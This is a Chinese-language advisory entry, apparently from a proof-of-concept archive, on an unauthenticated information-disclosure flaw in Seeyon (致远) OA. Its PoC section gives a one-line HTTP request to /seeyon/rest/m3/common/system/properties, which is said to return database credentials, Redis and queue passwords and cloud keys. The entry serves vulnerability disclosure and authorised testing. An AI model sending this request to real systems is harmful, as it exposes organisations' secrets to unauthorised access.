---
title: 致远OA /seeyon/rest/m3/common/system/properties 信息泄露漏洞
cve: ''
severity: 高危
type: 信息泄露
vendor: 致远
product: 致远OA
published: '2026-02-06'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/TPTevdhl-ZJDZk7t4jBUI7eTpkWmiOP1Few0jerciNk4RSbozW8fvzXQ4pFLG5qG1iWIhp8fXasjMyj1NNZW70i0-AVbs8SA3m-i2gHIbxJO-AI-r0Z7JlHQVrkj
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E8%87%B4%E8%BF%9COA/%E8%87%B4%E8%BF%9COAV52019%E7%B3%BB%E7%BB%9Fproperties%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3214985.html
- https://gitee.com/hxyue/POC1/blob/main/%E8%87%B4%E8%BF%9COAV52019%E7%B3%BB%E7%BB%9Fproperties%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://github.com/AboSteam/POPC/blob/main/%E8%87%B4%E8%BF%9COAV52019%E7%B3%BB%E7%BB%9Fproperties%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3241259.html
- https://cn-sec.com/archives/3218669.html
- https://cn-sec.com/archives/3194396.html
- https://blog.csdn.net/2401_87438300/article/details/142443991
- https://leeyuxun.github.io/%E8%87%B4%E8%BF%9COA%E6%BC%8F%E6%B4%9E%E9%9B%86%E5%90%88.html
---

# 致远OA /seeyon/rest/m3/common/system/properties 信息泄露漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/TPTevdhl-ZJDZk7t4jBUI7eTpkWmiOP1Few0jerciNk4RSbozW8fvzXQ4pFLG5qG1iWIhp8fXasjMyj1NNZW70i0-AVbs8SA3m-i2gHIbxJO-AI-r0Z7JlHQVrkj) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：信息泄露
- **影响产品**：致远OA
- **收录日期**：2026-02-06
- **PoC 状态**：Public

## 描述

致远OA系统存在配置信息泄露漏洞，未授权访问者可获取完整的系统配置信息，包括数据库连接串、用户名密码、Redis配置、消息队列密码、云服务密钥等敏感数据。

## PoC

```http
GET /seeyon/rest/m3/common/system/properties HTTP/1.1
```

独立文件：[`pocs/2026/2026_致远oa-seeyon-rest-m3-common-system-properties-信息泄露漏洞.http`](../../pocs/2026/2026_致远oa-seeyon-rest-m3-common-system-properties-信息泄露漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E8%87%B4%E8%BF%9COA/%E8%87%B4%E8%BF%9COAV52019%E7%B3%BB%E7%BB%9Fproperties%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3214985.html
- https://gitee.com/hxyue/POC1/blob/main/%E8%87%B4%E8%BF%9COAV52019%E7%B3%BB%E7%BB%9Fproperties%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://github.com/AboSteam/POPC/blob/main/%E8%87%B4%E8%BF%9COAV52019%E7%B3%BB%E7%BB%9Fproperties%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3241259.html
- https://cn-sec.com/archives/3218669.html
- https://cn-sec.com/archives/3194396.html
- https://blog.csdn.net/2401_87438300/article/details/142443991
- https://leeyuxun.github.io/%E8%87%B4%E8%BF%9COA%E6%BC%8F%E6%B4%9E%E9%9B%86%E5%90%88.html
